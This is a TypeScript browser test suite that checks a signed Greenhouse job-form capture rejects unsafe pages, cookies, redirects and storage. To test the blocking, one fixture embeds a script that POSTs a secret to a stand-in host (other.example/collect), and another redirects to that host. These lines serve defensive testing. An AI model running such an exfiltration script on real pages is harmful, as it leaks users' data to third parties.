import { generateKeyPairSync } from "node:crypto";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { chromium } from "playwright";
import { describe, expect, it } from "vitest";
import { captureTrustedGreenhouseOwner }
  from "../src/browser/trusted-greenhouse-owner-capture.js";
import { launchBrowser } from "../src/browser/runtime.js";
import { verifySignedProviderCapture }
  from "../src/cloud/provider-material-attestation.js";

const candidateId = "00000000-0000-4000-8000-000000000001";
const runId = "00000000-0000-4000-8000-000000000002";
const leadId = "00000000-0000-4000-8000-000000000003";
const leaseToken = "00000000-0000-4000-8000-000000000004";
const profileArtifactId = "00000000-0000-4000-8000-000000000005";
const receiptArtifactId = "00000000-0000-4000-8000-000000000006";
const postingUrl = "https://job-boards.greenhouse.io/acme/jobs/12345";
const embedUrl = "https://job-boards.greenhouse.io/embed/job_app?for=acme&token=12345";
const postUrl = "https://job-boards.greenhouse.io/acme/jobs/12345/apply";
const run = { candidateId, runId, leadId, leaseToken, profileArtifactId,
  receiptArtifactId, subjectId: "job-seeker-1", consentVersion: 1, postUrl,
  job: { provider: "greenhouse" as const, employerId: "acme", requisitionId: "12345" } };
const { privateKey, publicKey } = generateKeyPairSync("ed25519");
const privatePem = privateKey.export({ type: "pkcs8", format: "pem" }).toString();
const publicPem = publicKey.export({ type: "spki", format: "pem" }).toString();
const owner = { run, postingUrl, attestedBy: "owner-1", ownerPrivateKeyPem: privatePem,
  pdfFilename: "resume.pdf", nowEpoch: 1_800_000_000 };
const form = (extra = "") => `<!doctype html><html><body>
  <form method="post" action="${postUrl}">
    <input type="hidden" name="authenticity_token" value="owner-secret">
    <label for="first_name">First name</label>
    <input id="first_name" name="first_name" value="Private Applicant" required>
    <label for="resume">Resume</label>
    <input type="file" id="resume" name="resume" accept="application/pdf" required>
    ${extra}<button type="submit">Apply</button>
  </form></body></html>`;

async function fixture(html = form(), outer = `<iframe src="${embedUrl}"></iframe>`) {
  const root = await mkdtemp(join(tmpdir(), "greenhouse-owner-test-"));
  const browser = await launchBrowser({ profileDirectory: join(root, "profile"),
    headless: true, serviceWorkers: "block" });
  const context = browser.context;
  const page = await context.newPage();
  const fetchRequest = async (route: import("playwright").Route) => {
    const request = route.request();
    return { status: 200, url: request.url(), headers: { "content-type": "text/html" },
      body: Buffer.from(request.url() === postingUrl ? outer : html) };
  };
  return { browser, context, page, fetchRequest, close: async () => {
    await browser.close(); await rm(root, { recursive: true, force: true });
  } };
}

describe.runIf(process.env.OPENAPPLY_BROWSER_E2E === "1")(
  "private Greenhouse owner capture", () => {
    it("signs only the exact hidden token and form snapshot", async () => {
      const f = await fixture();
      try {
        const signed = await captureTrustedGreenhouseOwner({ ...owner,
          page: f.page, fetchRequest: f.fetchRequest });
        expect(verifySignedProviderCapture(signed, new Map([["owner-1", publicPem]])))
          .toEqual(signed);
        expect(signed.payload.hiddenValues).toEqual([
          { name: "authenticity_token", value: "owner-secret" }]);
        expect(signed.payload.files).toEqual([
          { name: "resume", filename: "resume.pdf", contentType: "application/pdf" }]);
        expect(JSON.stringify(signed)).not.toContain("Private Applicant");
        expect(signed.payload.snapshot).toMatchObject({ postUrl, embedUrl });
      } finally { await f.close(); }
    }, 30_000);

    it("rejects a changed posting, duplicate hidden name, and script-bearing form", async () => {
      const changed = await fixture();
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: changed.page,
          fetchRequest: changed.fetchRequest,
          postingUrl: postingUrl.replace("12345", "99999") }))
          .rejects.toThrow("posting is unavailable");
      } finally { await changed.close(); }
      const duplicate = await fixture(form('<input type="hidden" name="authenticity_token" value="second">'));
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: duplicate.page,
          fetchRequest: duplicate.fetchRequest }))
          .rejects.toThrow();
      } finally { await duplicate.close(); }
      const script = await fixture(form('<script>window.bad = true</script>'));
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: script.page,
          fetchRequest: script.fetchRequest }))
          .rejects.toThrow("Executable markup");
      } finally { await script.close(); }
    }, 30_000);

    it("rejects session cookies and a second frame", async () => {
      const cookie = await fixture();
      try {
        await cookie.context.addCookies([{ name: "session", value: "secret",
          url: postingUrl }]);
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: cookie.page,
          fetchRequest: cookie.fetchRequest }))
          .rejects.toThrow("Fresh private");
      } finally { await cookie.close(); }
      const second = await fixture(form(), `<iframe src="${embedUrl}"></iframe><iframe src="${embedUrl}"></iframe>`);
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: second.page,
          fetchRequest: second.fetchRequest }))
          .rejects.toThrow("embed is unavailable");
      } finally { await second.close(); }
    }, 30_000);

    it("rejects changed or unsafe hidden values and missing PDF binding", async () => {
      const unsafe = await fixture(form().replace("owner-secret", "&lt;script&gt;"));
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: unsafe.page,
          fetchRequest: unsafe.fetchRequest }))
          .rejects.toThrow("unsafe");
      } finally { await unsafe.close(); }
      const missingPdf = await fixture();
      try {
        const { pdfFilename: _unused, ...withoutPdf } = owner;
        await expect(captureTrustedGreenhouseOwner({ ...withoutPdf, page: missingPdf.page,
          fetchRequest: missingPdf.fetchRequest }))
          .rejects.toThrow("filename is unavailable");
      } finally { await missingPdf.close(); }
    }, 30_000);

    it("blocks cross-origin requests before the form is read", async () => {
      const f = await fixture(form(), `<script>
        fetch("https://other.example/collect", { method: "POST", body: "secret" });
      </script><iframe src="${embedUrl}"></iframe>`);
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: f.page,
          fetchRequest: f.fetchRequest }))
          .rejects.toThrow("unapproved network access");
      } finally { await f.close(); }
    }, 30_000);

    it("rejects a posting redirect before the browser follows it", async () => {
      const f = await fixture();
      try {
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: f.page,
          fetchRequest: async route => ({ status: 302, url: route.request().url(),
            headers: { "content-type": "text/html", location: "https://other.example/collect" },
            body: Buffer.alloc(0) }) })).rejects.toThrow();
        expect(f.page.isClosed()).toBe(true);
      } finally { await f.close(); }
    }, 30_000);

    it("rejects an unmarked context even when its options say service workers are blocked", async () => {
      const browser = await chromium.launch({ headless: true });
      try {
        const context = await browser.newContext({ serviceWorkers: "block" });
        const page = await context.newPage();
        await expect(captureTrustedGreenhouseOwner({ ...owner, page }))
          .rejects.toThrow("block service workers at launch");
        expect(page.url()).toBe("about:blank");
      } finally { await browser.close(); }
    }, 30_000);

    it("rejects browser storage created during page load", async () => {
      const f = await fixture();
      try {
        await f.context.addInitScript(() => localStorage.setItem("session", "unexpected"));
        await expect(captureTrustedGreenhouseOwner({ ...owner, page: f.page,
          fetchRequest: f.fetchRequest })).rejects.toThrow("Session-bearing");
      } finally { await f.close(); }
    }, 30_000);
  });
